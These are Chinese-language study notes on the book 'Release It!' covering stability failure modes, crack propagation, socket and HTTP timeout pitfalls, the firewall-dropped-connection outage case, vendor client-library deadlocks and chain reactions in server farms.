> - **strain（应变）**：机械系统中材料在应力下的**形变**。计算机里同样发生：来自信用卡处理方的 stress 会让 strain 传播到系统其他部分，产生**远程怪异效应** —— 可能是**Web 服务器 RAM 占用升高**，也可能是**数据库服务器 I/O 速率异常**。

> [!question] 自测
> 系统 RAM 缓慢上涨但没有什么请求量增加——第一个该怀疑什么？（答案：**下游 stress 产生的 strain**，例如慢响应导致会话/连接堆积。）

#### 3.2 Extending Your Life Span（p25）

> [!warning] 长寿的两大杀手：**内存泄漏**与**数据增长**
> 这两类“污泥（sludge）”都会在生产里杀死系统，而且**两者都极少在测试期被发现**。
> > “ Following Murphy’s Law, whatever you do not test against will happen. ”
> > 你**没有针对它做测试的，就一定会发生**。没测过午夜过后的崩溃 → 就一定会在午夜后崩；没测过运行 49 小时的 OOM → 就一定会在第 49 小时 OOM；没测过 7 天后才出现的内存泄漏 → 就一定会有 7 天后出现的内存泄漏。

> [!note] 为什么测不出来
> | 环境 | 应用实际存活时长 |
> |---|---|
> | 开发 | 平均短于 Netflix 上情景喜剧的一集 |
> | QA | 稍长，但**至少每天被回收一次**；且**不是持续负载** |
> | 负载测试 | **跑指定时长就退出**。厂商按小时收大钱，没人会让他们连跑一周；且开发团队共用企业网，不能连着几天干扰邮件和上网 |

> [!tip] 唯一有效的办法：自己做 longevity test
> 1. 如果可能，**专门留一台开发机**；上面跑 **JMeter / Marathon** 等负载工具。
> 2. **不要压得很重**，只是**持续不断地发请求**。
> 3. **每天让脚本松懈（slack）几个小时**，模拟深夜低峰 —— **这样才能暴露**连接池**超时和**防火墙**超时**（这是最容易被忽略的一条）。
> 4. 如果经济上不划算搭整套环境，**至少测重要的部分、把其余 stub 掉** —— 仍好过没有。
> 5. **兜底**：如果以上都不做，**生产就默认成为你的 longevity 测试环境** —— 你铁定能发现 bug，但这不是一个令人愉快的生活方式。

> [!note] “long time（长时间）”的可操作定义
> **取决于部署节奏：一个有用的工作定义是“两次代码部署之间的时间”。**
> - 若每周部署一次新代码 → 系统能连续跑两年不重启**根本不重要**；
> - 但**蒙大拿州西部的一个数据采集器**，实在不应该需要每周人手重启一次（除非你想住在蒙大拿西部）。

#### 3.3 Failure Modes（p26）

> [!abstract] 核心隐喻：钢板上的微观裂纹
> James R. Chiles 在 *Inviting Disaster* [Chi01] 中把**濒临失败的复杂系统**比作一块带有微观裂纹的钢板：
> - 在应力下，裂纹开始传播，**越来越快**；
> - **最终裂纹传播速度超过音速，金属发生爆炸性断裂**。
>
> **failure mode（失效模式）= 初始触发 + 裂纹蔓延到系统其余部分的方式 + 损坏的结果**，三者合称。

> [!warning] 最重要的一句话
> **“No matter what, your system will have a variety of failure modes.”** —— 否认失效的必然性，就**剥夺了你对它的控制和遏制能力**。
> 一旦接受“失效一定会发生”，你才能**设计系统对特定失效的反应**。就像汽车工程师设计**溃缩区（crumple zones）**（特意设计为首先失效以保护乘客的区域），你可以设计**安全的失效模式**去**容纳损害、保护系统其余部分**。
> Chiles 把这种保护叫 **crackstoppers（止裂孔/止裂机制）**。
> **如果你不设计自己的失效模式，你就会得到那些恰好涌现出来的、不可预测的、通常很危险的模式。**

#### 3.4 Stopping Crack Propagation（p27）

> [!abstract] 把「航空公司裂纹」按层次拆解 —— 每一层都能止裂（这是全书最有价值的分析范例）

| 层级 | 发生了什么裂纹 | 可能的**止裂**手段（**当时都没做**） |
|---|---|---|
| **①资源池层**（最低层） | 连接池被配置为**无资源时阻塞请求线程**，最终耗尽所有请求处理线程（**每台应用服务器实例各自独立发生**） | (a) 池**耗尽时可以创建更多连接**；(b) 池**只在有限时间内阻塞调用者**，而不是永远阻塞 |
| **②协议/调用层** | CF 因为把服务暴露为 EJB 而使用 RMI；**RMI 调用默认永不超时** → 调用方阻塞在读响应上。**每台实例的前 20 个调用方收到异常**（精确地说：`SQLException` 包在 `InvocationTargetException` 里，再包在 `RemoteException` 里），**第 21 个起调用开始阻塞** | (a) 在客户端给 RMI socket 设超时，例如装一个 **socket factory**，对它创建的所有 socket 调 `Socket.setSoTimeout()`；(b) 改用 **HTTP 式 web service**，客户端给 HTTP 请求设超时；(c) **不要让请求处理线程去做外部集成调用**（这样阻塞的线程可以被抛弃） |
| **③服务分组层** | CF 服务器全在同一个服务组 | 把 CF 服务器**划分到多个 service group**，让故障**限于其中一个组**，不至于撂倒所有 CF 用户。（本例中所有组会以同样方式裂开，但**并非总是如此**） |
| **④集成架构层**（最高层） | 同步调用链条 | (a) 改用**请求/应答消息队列** —— 这样**调用方从协议层面就知道“应答可能永远不来”**，必须作为协议的一部分处理；(b) 更激进：**用 tuple space（元组空间）**做“按条件匹配”的查询 —— 调用方去元组空间里找匹配的航班记录，CF 负责持续填充它 |

> [!note] 抽象原则
> **耦合越紧，这类编码错误传播的概率越大；反之，耦合度低的架构充当了减震器（shock absorbers），会削弱而不是放大错误的影响。**
> The more tightly coupled the architecture, the greater the chance this coding error can propagate.

> [!warning] 残酷结尾
> 以上任何一种都能阻止 `SQLException` 扩散到整个航空公司。**可悲的是，设计者在创建共享服务时根本没有考虑过“裂纹”的可能性。**

#### 3.5 Chain of Failure（p28）

> [!abstract] 失效链
> 每一次宕机底下都有一条像这样<｜hy_place▁holder▁no▁813｜>的事件链：一个小问题导致另一个，再导致下一个。事后看，**整条链仿佛不可避免**；单独估算这条链的概率会显得**极其不可能** ——
> **但这种“不可能”只有在把每个事件当作独立概率时才成立。**
> > “ A coin has no memory… The combination of events that caused the failure is **not** independent. **A failure in one point or layer actually increases the probability of other failures.** ”
> > 硬币没有记忆；但**引发故障的事件组合并不独立**：数据库变慢 → 应用服务器更可能 OOM。**因为层与层之间耦合着，事件并不独立。**

##### 精确术语（必背三连）

| 术语 | 定义 | 例子 |
|---|---|---|
| **Fault（缺陷状态）** | 一种**在你的软件内部制造了错误状态**的条件。可能源于**被触发的潜在 bug**，或**边界/外部接口上未被检查的条件** | 那个未捕获的 `SQLException`（由 failover 后的失效连接触发） |
| **Error（错误行为）** | **可见的不正确行为** | “你的交易系统突然买入一百亿美元的宝可梦期货” |
| **Failure（失效）** | **系统不响应**。 Failure is in the eye of the beholder —— 一台机器可能电源还亮着，但不对任何请求作答 | 值机亭全部无响应 |

> [!note] 关系链：**触发 fault → 打开裂纹 → fault 变成 error → error 引发 failure → 裂纹继续传播**
> 在失效链的每一步，来自 fault 的裂纹可能**加速、减速或停止**。一个**有大量耦合路径的高度复杂系统**提供了**更多可供裂纹传播的路径、更多产生 error 的机会**。
> **紧耦合加速裂纹**：EJB 调用的紧耦合让 CF 的资源耗尽变成了调用方更大的问题；而把**请求处理线程**与**外部集成调用**绑在一起，让一个远程问题变成了**停机**。

> [!tip]  preparedness 清单：对每一个外部调用 / I/O / 资源使用 / 预期结果，问「这能以哪些方式出错？」
> 1. 如果**根本连不上**怎么办？
> 2. 如果**建立连接要花 10 分钟**怎么办？
> 3. 如果**连上了又被断开**怎么办？
> 4. 如果**连上了但从对端拿不到响应**怎么办？
> 5. 如果**响应我的查询要花 2 分钟**怎么办？
> 6. 如果**同一时刻来了 10,000 个请求**怎么办？
> 7. 如果**应用要记录那条 SQLException 错误日志时磁盘满了**怎么办？（而 SQLException 又是因为网络被蠕虫拖垮导致的）
>
> **作者提醒**：穷举式 brute-force 只对**性命攸关的系统或火星车**可行 —— “ What if you actually have to deliver in this decade? ”（你还得在这十年里交付呢？）

> [!note] 社区的两个阵营
> | 阵营 | 主张 |
> |---|---|
> | **Fault tolerance 派** | 我们应当**使系统容错**：捕获异常、检查错误码，阻止 fault 变成 error |
> | **Let it crash 派** | 追求容错是徒劳的 —— 就像做“傻瓜-proof”设备，**宇宙总会送来更傻的傻瓜**。无论你试图捕获和恢复什么 fault，**总有意外发生**。所以要 **“let it crash”，从已知良好状态重启** |
>
> **共识（两派都同意的两点）**：①**fault 一定会发生，永远无法彻底防止**；②**必须阻止 fault 变成 error**。
> 你必须为自己的系统决定：**是冒 failure 的风险，还是冒 error 的风险** —— 即便你同时在努力防止两者。

#### 3.6 Wrapping Up（p30）

> [!note] 承上启下
> **每一次生产故障都是独一无二的**：没有两次事故共享完全相同（触发、断裂、传播）的失效链。但**随时间会浮现出稳定的模式**：某个轴向上的脆弱性、某种“这个问题倾向于朝那个方向放大”的倾向 —— 这就是**稳定性反模式**（Ch4）。
> 如果存在系统性的失效模式，那就会有一套通用的解法 —— **稳定性模式**（Ch5）。
> **这些模式无法阻止裂纹诞生 —— 没有任何东西可以。** 一组条件总会触发裂纹。**模式的作用是阻止裂纹传播：它们帮助遏制损害、保留部分功能，而不是听任完全失效。**
> 作者原话：“ First, the bad news. We must travel through the valley of shadows before we can reach the plateau of enlightenment. ” —— **先看坏消息（反模式），再看好消息。**

---

### 第 4 章 Stability Antipatterns（p31）

> [!abstract] 本章主线
> 本章逐个拆 **12 个稳定性反模式**。每一个都会**制造、加速或放大裂纹**。
> **“简单避开这些反模式是不够的。一切都会坏。Fault 不可避免。** 别假装你能消除每一种故障源 —— 自然或人为总会制造更大的灾难。**Assume the worst. Faults will happen.** 所以要审视的是：**fault 悄悄溜进来之后会发生什么。**

> [!note] 本章的两个时代背景数据（用于论证“为什么现在更糟”）
> | 事实 | 数据 |
> |---|---|
> | “software crisis” 出处 | **1968 年首届 NATO 软件工程会议** 创造该词（有意思的是，**“software engineering” 一词似乎也源于此**；据说是为了让某些与会者能报销差旅才这么命名 —— “那个问题到现在也没怎么变”） |
> | 用户规模漂移 | client/server 时代 **100 活跃用户就算大系统**；现在谈**数百万**；**首个十亿用户站点已经出现**（2016 年 Facebook 宣布 **1.13 billion DAU**） |
> | 缺陷容忍度 | Six Sigma 质量若套在 Facebook 上 = **每天 768,000 愤怒用户**（计算：$200 \text{ 请求/页} \times 1.13\times10^9 \text{ DAU} \times 3.4\times10^{-6} \approx 768{,}400$）。**五个九远远不够。** |

> [!warning] Chiles 的两个概念 —— 解释“大系统为什么比小系统挂得更快”
> - **High interactive complexity（高交互复杂性）**：系统运动部件与**隐藏内部依赖**多到**大多数运维人员的心智模型要么不完整、要么干脆是错的**。此时运维人员的本能动作，结果从**无效到主动有害**不等。这种隐藏链接会导致 “**problem inflation（问题膨胀）**”，把小 fault 变成大 failure。代表案例：**Three Mile Island 核事故**中冷却监控与控制系统的隐藏链接。**这些链接在复盘时总显得显而易见，但事前极难预料。**
> - **Tight coupling（紧耦合）**：让裂纹能跨越层/系统边界**传播或繁殖**。一个组件失效 → 负载重新分给同层 peer、给调用方引入延迟与压力 → **下一个组件更可能失效** → 最终整体崩溃。紧耦合可以出现在应用代码内、系统间调用里，或**任何资源有多个消费者的地方**。

---

#### 4.1 Integration Points（p33）

> [!abstract] 一句话
> **Integration points are the number-one killer of systems（集成点是系统的头号杀手）。**
> 自 1996 年以来作者就没见过一个“纯网站”项目 —— **一切都是集成项目**（HTML 皮 + 前端 app + API + 移动 app 的某种组合）。**每个 socket、进程、管道或 RPC 都可能挂**，甚至数据库调用也会以明显或微妙的方式挂住。

##### 4.1.1 Butterfly 与 Spiderweb：两种上下文图（p33）

> [!info] 建议复习原书图表：第 33–34 页 - 图 4-1 / 4-2 / 4-3（Butterfly、有序 Spiderweb、Black Widow）
> 一句话概括：Butterfly = 一个中心系统，一侧大量 Provider fan-in、另一侧大量 Caller fan-out；Spiderweb = 众多服务互相调用，若治理得当会形成**分层的 rank**，否则就是黑寡妇式的混乱蛛网。
> **核心结论：所有这些拓扑的共同特征是“连接数多于服务数”。**
> ⚠️ **原文疑似笔误（显式标注）**：正文写作 “A butterfly style has **2N** connections, a spiderweb might have up to **2N**, and yours falls somewhere in between.” 两个结构同为 2N 却说“你的介于两者之间”，**逻辑不自洽**；扫描件很可能把上标的 **$N^2$**（$N^2$ 更符合“蛛网全互联”的量级）识别成了 “2N”。复习时按 “butterfly ≈ $O(N)$，spiderweb ≈ $O(N^2)$” 理解。

| 拓扑 | 结构 | 备注 |
|---|---|---|
| **Butterfly（蝴蝶）** | 中央系统一侧扇入大量 Provider feed，另一侧扇出大量 Caller / User Role | “有人会叫它 monolith，但那有贬义；它可能是一个**职责很多、但分解得很漂亮**的系统” |
| **Spiderweb（蛛网，有序）** | 多 boxes、**调用穿层形成 rank**（分层） | 需要“勤奋 + 一点运气” |
| **Spiderweb（黑寡妇型）** | 混乱无层 | 治理失败的形态 |

> [!warning] 趋势判断（原文）
> **服务越小越多、越是把功能外包给 SaaS、越是 API first，这个问题只会越严重。**

##### 4.1.2 真实案例：你到底有多少条 feed？（p35）

> [!note] “You Have How Many Feeds?” —— 大型零售商 replatform 项目
> 为了给生产环境开防火墙规则，团队排查已部署的连接；然后需要给**进出生产环境的 feed** 加规则，于是被指向了**企业集成的项目经理** ——
> **线索 1：** 除他之外没人能说清全部 feed 都是什么。
> **线索 2：** 站点重建项目**有自己专属的、全职负责集成的项目经理**。
>
> 该 PM 掏出自己的**集成数据库**，跑了个定制报表，给出连接明细：
> - **入站 feed**：库存、定价、内容管理、CRM、ERP、MRP、SAP、WAP、BAP、BPO、R2D2、C3P0（后四个是作者的玩笑吐槽）
> - **出站数据抽取**：CRM、履约、预订、授权、反欺诈、地址标准化、排班、物流……
> - **数据库中记录的字段**：同步/异步、批量还是涓流（trickle feed）、源系统、频率、数据量、交叉引用号、业务负责人等
>
> **作者的矛盾心情**：一方面佩服这位 PM 把集成台账维护得这么全；另一方面**沮丧于他居然需要一个数据库来维护它**。
> **结局**：站点上线后被稳定性问题缠身 —— “就像家里有个新生儿，我每天凌晨 3 点被最新的崩溃叫醒。”
> > **“我从未统计过，但我确信：每一条同步集成点都至少造成过一次宕机。”**

##### 4.1.3 Socket-Based Protocols（p35）

> [!note] 基础事实
> 除**命名管道（named pipes）**和**共享内存 IPC** 外，几乎所有高层集成协议都跑在 socket 上。高层协议自带失效模式，但**全部都受制于 socket 层的失效**。

> [!abstract] TCP 三次握手与「慢失效」机制（本小节最核心）

| 步骤 / 情形 | 机制与后果 |
|---|---|
| **最快失败** | 目标端口**没人监听** → 远端立刻回 **TCP reset** → 调用方拿到异常/魔法返回值。<**10 毫秒**（同一交换机下） |
| **正常握手** | SYN → SYN/ACK → ACK，三次包建立连接 → 应用互发数据。（TCP 也定义了 simultaneous open，client/server 模式下罕见） |
| **最慢失败：listen queue 满了** | 远端在监听但被连接请求打爆 → 端口的 **listen queue**（已发 SYN 但未回 SYN/ACK 的挂起连接数）被占满 → 之后的连接尝试**被快速拒绝**。但**处在半建立状态的那个 socket 最糟**：调用 `open()` 的线程会**阻塞在操作系统内核里**，直到远端终于 accept 或连接尝试超时 |
| **超时量级** | **连接超时随 OS 不同而不同，但通常以「分钟」计量！调用线程可能为了等远端而阻塞十分钟！** |
| **读超时** | 能连上、也发了请求，但服务端迟迟不读/不回 → `read()` 一直阻塞；**默认往往是永远阻塞**。想跳出必须**自己设置 socket 超时**，并且准备好捕获超时的异常 |

> [!note] 黄金句式
> “ Every architecture diagram ever drawn has boxes and arrows… **A new architect will focus on the boxes; an experienced one is more interested in the arrows.** ”
> （新架构师关注方框，有经验的架构师更关注箭头。）
>
> 箭头的本质是：它是**网络连接的抽象**，而“网络连接”本身又是**抽象的抽象** —— 网络上你永远只能看到**包（packet）**；而 “packet” 也是抽象（线上只是电子或光子）。**关键在于：要选择当下有用的那一层抽象。**

> [!warning] **Fast vs Slow 网络失效（必背）**
> | | 特征 | 后果 |
> |---|---|---|
> | **Fast failure** | “connection refused” 等，**几毫秒**返回 | 调用方立刻拿到异常，可处理 |
> | **Slow failure** | 例如**丢失 ACK**，线程**阻塞几分钟**后才抛异常 | **阻塞的线程无法处理其他事务 → 整体容量下降；若所有线程都阻塞 → 服务器事实上宕机** |
>
> **结论：慢响应比没响应糟糕得多（a slow response is a lot worse than no response）。**

##### 4.1.4 真实案例：The 5 A.M. Problem（p38）

> [!abstract] 事故链条 —— 防火墙悄悄丢弃空闲连接 + LIFO 连接池
> **现象**：站点每天都在**几乎正好凌晨 5 点**完全挂住；约 **30 个实例**在 **5 分钟窗口**（URL pinger 的分辨率）内全部挂起。**重启应用服务器总能解决。**
> **时机很糟**：午夜到 5 点只有约 **100 事务/小时**；随后东海岸上线（比中部时区早 1 小时）流量开始爬升。**在人们开始真正使用站点时重启所有应用服务器，算是“次优”方案。**

> [!note] 排查三步
> 1. **第三天**取 thread dump：实例在跑，但**所有请求处理线程阻塞在 Oracle JDBC 库里，具体在 OCI 调用中**（当时用的是 thick-client 驱动，为了更好的 failover 能力）。剔除“只是阻塞在进入 synchronized 方法”的线程后，**活动线程全在低层 socket read/write 调用里**。
> 2. **抓包**（`tcpdump` + `ethereal`）：应用服务器发给数据库的数据包**极少且没有回复**；数据库侧到应用服务器侧**什么都没有**。而监控显示数据库**活着且健康**：无阻塞锁、run queue 为 0、I/O 率微不足道。
> 3. 为了保 SLA 只能重启。次日凌晨问题重现，这次作者去看了**数据库网络侧的流量**：**Zilch（什么都没有）。**
> > “ The utter absence of traffic on that side of the firewall was like **Sherlock Holmes’ dog that didn’t bark in the night** —— **没有活动本身就是最大的线索。** ”
> 作者据此提出假设，然后**反编译了应用服务器的资源池类**，确认假设成立。

> [!tip] Packet Capture 工具箱（sidebar，p38）
> | 工具 | 用途与注意 |
> |---|---|
> | **`tcpdump`** | UNIX 抓包；**promiscuous（混杂）模式**指示 NIC 接收所有经过该网线的包（**包括寻址给其他机器的**） |
> | **Wireshark**（当时名为 Ethereal，www.wireshark.org） | 既能抓包也能在 **GUI 里展示包结构**；**跑在 X Window System 上**，需要一大堆库 —— **Docker 容器或 AWS 实例里可能根本没装** |
> | **推荐做法** | **用 `tcpdump` 非交互地抓包，然后把 capture 文件搬到非生产环境里分析** |
>
> Wireshark 抓家庭网络的示例（第 39 页截图）：第 1 个包是 **ARP 请求**（无线网桥问有线 modem）；第 2 个包令人意外 —— 对 Google 的 HTTP 查询 `/safebrowsing/lookup`；第 3–4 个包是 `michaelnygard.dyndns.org` 的 **DNS 查询与响应**；第 **5、6、7** 个包是 **TCP 三次握手**。
> **封装层次**（中间面板）：最外层 **Ethernet 帧** → 内含 **IP 包** → 内含 **TCP 包** → TCP 的 **payload 是 HTTP 请求**。
> **两条忠告**：①**没有明确授权不要在网络上抓包**；②手边备一本 *The TCP/IP Guide* [Koz05] 或 *TCP/IP Illustrated* [Ste93]。

> [!warning] 根因（三个事实叠加，务必能复述）
> 1. **TCP 连接只是抽象** —— 它只作为两端机器内存里的对象存在。**一旦建立，即使双方一个包都不发，连接可以存在好几天。** 路由可以改变、物理链路可以断掉再重连 —— **都没关系，只要两端的计算机认为连接还在，连接就在。**
> 2. **防火墙 = 专用路由器 + ACL**，但它会维护一张**已建立连接的表**（如 “192.0.2.98:32770 is connected to 192.168.1.199:80”）。**这张表是有限的。** 除了连接端点，它还记录 **“last packet” 时间** —— **太久没有包经过，就假定端点已死，直接从表里删掉这条连接。** 而 **TCP 从来没为“连接中间有一个智能设备”设计过 —— 没有任何办法让第三方通知两端“你们的连接正在被拆除”。** 两端仍认为连接无限期有效。
> 3. 防火墙本可以发 **ICMP reset** 表示路由不通，但它被配置为**抑制此类 ICMP**（因为坏人可用 ICMP 做网络探测）—— 这是一道**内网防火墙**，却被按照“外层终将被攻破”的假设来配置。于是它**直接丢包**。
>
> 后果：此后的读写**既不会产生 TCP reset，也不会产生半开 socket 错误**；TCP/IP 栈发包 → 等 ACK → 没等到 → **重传**，周而复始。
> | 平台 | 具体参数 |
> |---|---|
> | 作者的 Linux（**2.6 系列内核**） | **`tcp_retries2` 默认值 15** → 超时约 **20 分钟** 后 TCP/IP 栈才通知 socket 库连接已断 |
> | 当时使用的 **HP-UX** 服务器 | **30 分钟**超时 |
> | **写 socket** | 应用那一行 write 调用**可能阻塞三十分钟**！ |
> | **读 socket** | **更糟 —— 可能永久阻塞。** |

> [!note] 为什么是 5 点整、为什么是全部 30 台
> 反编译发现那个资源池用的是 **LIFO（last-in, first-out）策略**：
> - 夜间低峰流量极低，一个请求把**某个数据库连接**检出→使用→检回，**下一个请求又拿到同一条连接**；
> - **其余 39 条连接一直空闲**，空闲时间**远超防火墙上配置的 1 小时空闲连接超时**；
> - 流量一起来，这 **39 条/每台应用服务器** 的连接会**立刻全部卡死**；
> - 即便那条“好连接”还在服务页面，迟早会被某个**阻塞在另一个资源池上的线程**检出 → **好连接也被阻塞的线程占着** → **全站挂死**。

> [!tip] 解决方案逐个被否，最后是 Oracle DCD
> | 方案 | 为什么不行 / 行 |
> |---|---|
> | 检出资前先校验连接（跑 `SELECT SYSDATE FROM DUAL`） | 请求线程一样会挂 —— 白搭 |
> | 池自己记录连接空闲时间，**丢弃超过 1 小时的** | 丢弃需要**给数据库发包**做 session teardown → **一样会挂** |
> | 写一个 **“reaper” 线程**在连接将老未老时主动拆掉 | 复杂度开始失控 |
> | ✅ **Oracle Dead Connection Detection (DCD)** | 本用于发现**客户端崩溃**：数据库周期性发 ping 包，几次重试无响应就认为客户端挂了并释放资源。我们**不在乎客户端崩溃，我们需要的是那个 ping 包本身** —— 它**重置了防火墙的 “last packet” 计时器**，让连接保持存活。**“Dead connection detection kept the connection alive, which let me sleep through the night.”** |

> [!warning] 本节最有价值的方法论
> **“not every problem can be solved at the level of abstraction where it manifests.”** —— 不是每个问题都能在**它表现出来的那个抽象层**被解决。原因会在层与层之间**上下共振（reverberate up and down）**。
> **你必须学会向下钻至少两层抽象**，去找到那一层的“真相”才能真正理解问题。

##### 4.1.5 HTTP Protocols（p43）

> [!note] 现状：**REST with JSON over HTTP 是当今服务的通用语（lingua franca）**。所有基于 HTTP 的协议都用 socket，因此**继承了前述全部 socket 层问题**；此外 HTTP 自身（主要是**各种客户端库**）又加上新问题：

| HTTP 集成点的伤害方式 | 说明 |
|---|---|
| 接受 TCP 连接但**永不回复** HTTP 请求 | 调用方只能等读超时 |
| 接受连接但**不读请求** | 请求体很大时会**填满服务方的 TCP window** → 导致**调用方 TCP 缓冲区填满** → **socket write 阻塞** → **连请求都发不完** |
| 返回**调用方不认识的状态码** | 例如 `418 I’m a teapot`，或更现实的 `451 Resource censored` |
| 返回**调用方不会处理的 content type** | 例如返回一个通用 Web 服务器的 **HTML 404 页**而不是 JSON。**特别阴损的一种：你的 ISP 在 DNS 查询失败时会注入一个 HTML 页面。** |
| **声称在发 JSON，实际发别的** | 纯文本、内核二进制、甚至 “Weird Al Yankovic MP3s” |

> [!tip] HTTP 客户端库的选型准则（原文三条）
> 1. 选用**允许细粒度控制超时**的客户端库 —— **必须同时能设 connection timeout 和 read timeout**；
> 2. 选用**允许控制响应处理方式**的库；
> 3. **避免**那些试图**把响应直接映射成领域对象**的库。**把响应当初“数据”对待**，直到你确认它符合预期为止 —— **在决定从中提取什么之前，它就是 map（字典）和 list 里的文本。**（此主题在 Ch11 Security 会再回到。）

##### 4.1.6 Vendor API Libraries（p44）

> [!warning] 残酷现实
> 你可能会以为企业软件厂商**既然卖给了这么多客户**，客户端库也一定 hardening 过 —— **服务端软件或许是，但它们的客户端库很少如此。** 这些库就是普通开发者写出来的普通代码，质量、风格、安全性同任何随机样本一样参差不齐。

| 困境 | 细节 |
|---|---|
| 控制力极弱 | 厂商不开源 → 最好情况是你**反编译**（如果语言允许）→ 发现问题 → 报 bug；有足够影响力才能催厂商修，且**还得你已经用上了最新版本**。**作者坦承自己干过：修好厂商的 bug，重新编译出一个临时版本用着，等官方补丁。** |
| **头号稳定性杀手是「阻塞」** | 内部资源池、socket read、HTTP 连接、甚至老式 Java 序列化 —— vendor 库里到处是不安全的编码实践 |

> [!note] 经典死锁示例（deadlock minefield）
```java
// stability_anti_patterns/UserCallback.java
public interface UserCallback {
    public void messageReceived(Message msg);
}

// stability_anti_patterns/Connection.java
public interface Connection {
    public void registerCallback(UserCallback callback);
    public void send(Message msg);
}
```
> “ I’m sure this looks quite familiar. **Is it safe? I have no idea.** ”
> - 光看代码**看不出执行上下文**：你必须知道 `messageReceived()` **运行在哪个线程上**，否则你不知道该线程**已经持有哪些锁** —— 栈上可能已经有**十几个 synchronized 方法**。
> - **经典死锁配方**：线程 1 持有锁 A 需要 B，线程 2 持有锁 B 需要 A。**经典解法**是**永远按同一顺序获取锁、按相反顺序释放** —— 但这**只有在你知道该线程会获取两把锁、且你能控制获取顺序时才有用**。
> - 即便接口方法**不能被声明为 synchronized**（Java 不允许），**实现类可以把 `messageReceived()` 声明为 synchronized**。结合库的线程模型和回调耗时，这**可能阻塞客户端库内部的线程**。
> - **“像堵住的下水道”**：那些被阻塞的线程会导致**调用 `send()` 的线程阻塞** → 极可能就是**请求处理线程被占死** → **应用不如算是宕了。**

##### 4.1.7 Countering Integration Point Problems（p45）

> [!tip] 对策清单
> | 手段 | 作用 |
> |---|---|
> | **断路器 Circuit Breaker（p95）** 与 **Decoupling Middleware（p117）** | 对付集成点故障**最有效的稳定性模式** |
> | **Testing**：犬儒软件要能处理**形式与功能的违约**（畸形 header、连接被突然关闭） | 见 **Test Harnesses（p113）** |
> | **Test harness = 行为可控的模拟器**，每个集成点一个 | 吐 canned response → 利于功能测试 + **与目标系统隔离**；还应能模拟各种**系统与网络故障** |
> | **稳定性测试的做法**：在系统承受**相当大负载**时，把 harness 上**所有开关都打开（flip all the switches）** | 负载必须来自**一堆工作站或云实例**，绝不是几个测试员在桌面上点几下 |
> | **超时** Timeouts（p91）、**握手** Handshaking（p111） | 防御性编程组合拳 |

> [!note] Remember This（总结四条）
> 1. **Beware this necessary evil.** —— 集成点是“必要之恶”，每一个迟早都会以某种方式失败。
> 2. **Prepare for the many forms of failure.** —— 从各种网络错误到**语义错误**；你**不会**收到通过既定协议送来的漂亮错误响应，你会看到**协议违约、慢响应或干脆挂住**。
> 3. **Know when to open up abstractions.** —— 调试集成点故障通常要**剥开一层抽象**；因为多数故障**违反的是高层协议**，在应用层很难调试 —— **抓包（packet sniffer）和其他网络诊断工具能帮上忙**。
> 4. **Failures propagate quickly.** —— 远端系统的故障很快变成你的问题，通常表现为**级联失效**。

---

#### 4.2 Chain Reactions（p46）

> [!abstract] 一句话
> 如果一个成员因失败而离线，剩下的必须**替它扛（pick up the slack）**；**增加的负载让它们更容易失败**，于是下一个也倒下 —— 这就是**连锁反应（chain reaction）**。它会迅速拖垮**整个层**，并可能进一步在调用层引发**级联故障**。

> [!note] 背景：**水平扩展（horizontal scaling）** 是当今主流 —— 通过增加更多服务器增加容量（称之为 “farms”）；垂直扩展（加 core / 内存 / 存储）有它的位置，但大多数交互式负载跑在水平扩展的 farm 上。
> - 水平集群**免疫单点故障**（**自我拒绝攻击除外，见 p69**），但**有一种与负载相关的失效模式**：例如并发 bug 导致的 race condition **在高负载下比低负载下更常出现**。

> [!info] 建议复习原书图表：第 47–48 页 - 图 4-4 / 4-5（8 节点 farm 故障前后）
> 一句话概括：8 台服务器各承担 **12.5%**；一台倒下后，剩下 **7 台各承担 14.3%**。
> **核心结论（注意这个数字陷阱）**：**虽然每台服务器只是多承担了总量的 1.8 个百分点，但它自身的负载增加了约 15%。** 更极端的**双节点集群**：幸存者的负载**翻倍**（原有的 50% + 死掉的 50%）。

> [!warning] 连锁反应的本质与唯一解
> **A chain reaction occurs when an application has some defect — usually a resource leak or a load-related crash.**
> 因为讨论的是**同构（homogeneous）层**，**这个缺陷必然存在于每一台服务器上。** 因此：
> **消灭连锁反应的唯一办法是修掉底层缺陷（fix the underlying defect）。**
> **舱壁** Bulkheads（p98）**有时**能帮上忙 —— 它能把**一次连锁反应拆成两次、以不同速率发生**的连锁反应，但不能消灭它。

> [!note] 传播路径
> - 一层里的连锁反应**很容易导致调用层的级联失效**；
> - 连锁反应**有时由阻塞线程引发**：应用所有请求处理线程阻塞、不再响应 → 入站请求被分发到**同层其他服务器** → 增加它们失败的概率。

##### 4.2.1 真实案例：Searching...（p48）

> [!abstract] 搜索引擎集群的“加速崩溃”曲线
> **背景**：某零售商主品牌，**50 万 SKU、100 个品类** —— 搜索不是锦上添花而是必需。**十几台搜索引擎**躲在**硬件负载均衡器**后面；应用服务器连**虚拟 IP**，LB 分发查询并做**健康检查**。
>
> **故障模式**：搜索引擎有**内存泄漏** bug。**在普通流量下（还不是假日季），搜索引擎每天中午左右开始熄灯。** 因为整个上午每台引擎承担同样的负载比例，它们**几乎同时崩溃**。
> **加速效应（这是连锁反应的指纹）**：查看 “last response” 时间戳的图表，作者看到非常清晰的**加速崩溃模式**：
> | 间隔 | 时长 |
> |---|---|
> | 第 1 次崩溃 → 第 2 次 | **5–6 分钟** |
> | 第 2 次 → 第 3 次 | **3–4 分钟** |
> | 最后两台 | **相隔数秒** |
>
> **该系统同时也饱受级联失效与阻塞线程之苦**：丢掉最后一台搜索服务器后，**整个前端彻底锁死**。
> **临时对策**：在拿到厂商补丁之前（**花了几个月**），实行**每天重启的作息，卡住高峰时段：上午 11 点、下午 4 点、晚上 9 点。**

> [!tip] Remember This（四条）
> 1. **Recognize that one server down jeopardizes the rest.** —— 依赖它的其他层必须自我保护，否则会以级联失效一起倒下。
> 2. **Hunt for resource leaks.** —— 大多数连锁反应源于**内存泄漏**：一台 OOM 倒下 → 其他人替它扛 → **流量变大 → 泄漏更快**。
> 3. **Hunt for obscure timing bugs.** —— **隐晦的竞态条件**也会被流量触发：一台因死锁倒下 → 其他机器负载上升 → 更容易撞上死锁。
> 4. **Use Autoscaling.** —— 在云上，**给每个 autoscaling group 都创建健康检查**；scaler 会**关掉健康检查失败的实例并启新的**。**只要 scaler 的反应快于连锁反应传播，服务就可用。**
> 5. **Defend with Bulkheads.** —— **舱壁**能防止连锁反应端掉整个服务，**但对“那个确实倒掉的分区”的调用方没帮助** —— 那边要用**断路器**。

---

#### 4.3 Cascading Failures（p49）

> [!abstract] 一句话
> **A cascading failure occurs when a crack in one layer triggers a crack in a calling layer.**
